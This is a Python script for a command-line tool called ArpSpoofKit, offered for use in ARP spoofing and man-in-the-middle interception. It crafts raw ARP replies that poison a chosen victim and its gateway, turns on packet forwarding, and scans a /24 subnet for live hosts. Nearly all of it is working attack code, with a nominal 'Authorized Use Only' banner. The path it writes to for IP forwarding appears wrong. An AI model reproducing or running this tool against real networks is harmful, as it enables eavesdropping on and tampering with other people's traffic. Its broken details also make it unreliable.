#!/usr/bin/env python3
"""ArpSpoofKit - ARP Spoofing & MITM Tool v1.0"""
import socket,struct,sys,os,time,threading,subprocess
C="\033[38;2;0;255;255m";G="\033[38;2;57;255;20m";R="\033[38;2;255;50;50m"
Y="\033[38;2;255;255;0m";B="\033[1m";E="\033[0m";DIM="\033[38;2;100;100;120m"
BANNER=f"{R}{B}\n  ArpSpoofKit v1.0 — ARP Spoofing & Network MITM\n  [NeonOS Security Tools — Authorized Use Only]\n{E}"

def get_mac(iface):
    """Get MAC address of local interface"""
    try:
        with open(f"/sys/class/net/{iface}/address") as f:
            return f.read().strip()
    except: return "00:00:00:00:00:00"

def mac_to_bytes(mac_str):
    return bytes(int(x,16) for x in mac_str.split(":"))

def ip_to_bytes(ip): return socket.inet_aton(ip)

def send_arp(sock, iface, sender_ip, sender_mac, target_ip, target_mac, arp_op=2):
    """Craft and send raw ARP packet"""
    ETH_P_ARP=0x0806
    # Ethernet header
    dst_mac=mac_to_bytes(target_mac)
    src_mac=mac_to_bytes(sender_mac)
    eth_hdr=dst_mac+src_mac+struct.pack("!H",ETH_P_ARP)
    # ARP header
    arp=struct.pack("!HHBBH",
        0x0001,   # Hardware type: Ethernet
        0x0800,   # Protocol type: IP
        6,        # HW addr len
        4,        # Proto addr len
        arp_op    # Operation: 2=Reply, 1=Request
    )
    arp+=mac_to_bytes(sender_mac)+ip_to_bytes(sender_ip)
    arp+=mac_to_bytes(target_mac)+ip_to_bytes(target_ip)
    try:
        sock.send(eth_hdr+arp)
        return True
    except: return False

def get_host_mac(ip, iface="eth0"):
    """ARP scan to find MAC of host"""
    # Send ARP request
    BROADCAST="ff:ff:ff:ff:ff:ff"
    my_mac=get_mac(iface)
    try:
        ETH_P_ARP=0x0806
        sock=socket.socket(socket.AF_PACKET,socket.SOCK_RAW,socket.htons(ETH_P_ARP))
        sock.bind((iface,0))
        send_arp(sock,iface,socket.gethostbyname(socket.gethostname()),my_mac,ip,BROADCAST,arp_op=1)
        sock.settimeout(2)
        for _ in range(100):
            raw=sock.recv(60)
            if len(raw)<42: continue
            arp_op=struct.unpack("!H",raw[20:22])[0]
            if arp_op==2:  # ARP Reply
                sender_ip=socket.inet_ntoa(raw[28:32])
                if sender_ip==ip:
                    mac=":".join(f"{b:02x}" for b in raw[22:28])
                    sock.close(); return mac
        sock.close()
    except PermissionError: print(f"{R}[-] Root required{E}")
    except Exception as e: print(f"{R}[-] {e}{E}")
    return None

def arp_spoof(victim_ip, gateway_ip, iface="eth0", interval=2, verbose=True):
    """Main ARP spoofing loop"""
    print(BANNER)
    my_mac=get_mac(iface)
    print(f"{C}[*] Interface: {iface}  My MAC: {my_mac}{E}")
    print(f"{C}[*] Victim:  {victim_ip}{E}")
    print(f"{C}[*] Gateway: {gateway_ip}{E}")
    print(f"{Y}[i] Resolving MACs...{E}")

    victim_mac=get_host_mac(victim_ip,iface)
    gw_mac=get_host_mac(gateway_ip,iface)

    if not victim_mac: print(f"{R}[-] Cannot find victim MAC. Is the host up?{E}"); return
    if not gw_mac: print(f"{R}[-] Cannot find gateway MAC.{E}"); return

    print(f"{G}[+] Victim MAC:  {victim_mac}{E}")
    print(f"{G}[+] Gateway MAC: {gw_mac}{E}")

    # Enable IP forwarding
    print(f"{C}[*] Enabling IP forwarding...{E}")
    try:
        with open("/proc/sys/net/ip/ip_forward","w") as f: f.write("1")
        print(f"{G}[+] IP forwarding enabled{E}")
    except: print(f"{Y}[!] Could not enable IP forwarding (try manually){E}")

    try:
        ETH_P_ARP=0x0806
        sock=socket.socket(socket.AF_PACKET,socket.SOCK_RAW,socket.htons(ETH_P_ARP))
        sock.bind((iface,0))
    except PermissionError:
        print(f"{R}[-] Root required for raw sockets{E}"); return

    print(f"\n{G}{B}[+] ARP spoofing started! (Ctrl+C to stop){E}")
    pkt_count=0
    try:
        while True:
            # Tell victim: "I am the gateway"
            send_arp(sock,iface,gateway_ip,my_mac,victim_ip,victim_mac)
            # Tell gateway: "I am the victim"
            send_arp(sock,iface,victim_ip,my_mac,gateway_ip,gw_mac)
            pkt_count+=2
            if verbose: print(f"\r  {DIM}ARP packets sent: {pkt_count}{E}",end="",flush=True)
            time.sleep(interval)
    except KeyboardInterrupt:
        print(f"\n{Y}[i] Stopping — restoring ARP tables...{E}")
        for _ in range(5):
            send_arp(sock,iface,gateway_ip,gw_mac,victim_ip,victim_mac)
            send_arp(sock,iface,victim_ip,victim_mac,gateway_ip,gw_mac)
            time.sleep(0.5)
        try:
            with open("/proc/sys/net/ip/ip_forward","w") as f: f.write("0")
        except: pass
        print(f"{G}[+] ARP tables restored. IP forwarding disabled.{E}")
    finally:
        sock.close()

def scan_network(network_prefix, iface="eth0"):
    """Quick ARP scan of a /24 network"""
    print(f"{C}[*] ARP scanning {network_prefix}.0/24 on {iface}...{E}")
    live=[]
    my_mac=get_mac(iface)
    try:
        ETH_P_ARP=0x0806
        sock=socket.socket(socket.AF_PACKET,socket.SOCK_RAW,socket.htons(ETH_P_ARP))
        sock.bind((iface,0)); sock.settimeout(0.1)
        for i in range(1,255):
            ip=f"{network_prefix}.{i}"
            send_arp(sock,iface,"192.168.1.100",my_mac,ip,"ff:ff:ff:ff:ff:ff",arp_op=1)
        # Collect replies
        end=time.time()+3
        while time.time()<end:
            try:
                raw=sock.recv(60)
                if len(raw)<42: continue
                op=struct.unpack("!H",raw[20:22])[0]
                if op==2:
                    ip=socket.inet_ntoa(raw[28:32]); mac=":".join(f"{b:02x}" for b in raw[22:28])
                    if ip not in[h["ip"] for h in live]:
                        live.append({"ip":ip,"mac":mac}); print(f"  {G}[+]{E} {ip:<18} {mac}")
            except: pass
        sock.close()
    except PermissionError: print(f"{R}[-] Root required{E}")
    print(f"\n{C}[*] {len(live)} hosts found{E}")
    return live

def main():
    import argparse
    parser=argparse.ArgumentParser(description="ArpSpoofKit")
    sub=parser.add_subparsers(dest="cmd")
    sp=sub.add_parser("spoof",help="ARP spoof between victim and gateway")
    sp.add_argument("victim"); sp.add_argument("gateway")
    sp.add_argument("-i","--iface",default="eth0")
    sp.add_argument("--interval",type=float,default=2)
    sc=sub.add_parser("scan",help="ARP scan network")
    sc.add_argument("prefix",help="e.g. 192.168.1")
    sc.add_argument("-i","--iface",default="eth0")
    args=parser.parse_args()
    if args.cmd=="spoof": arp_spoof(args.victim,args.gateway,args.iface,args.interval)
    elif args.cmd=="scan": scan_network(args.prefix,args.iface)
    else: print(BANNER); parser.print_help()

if __name__=="__main__": main()
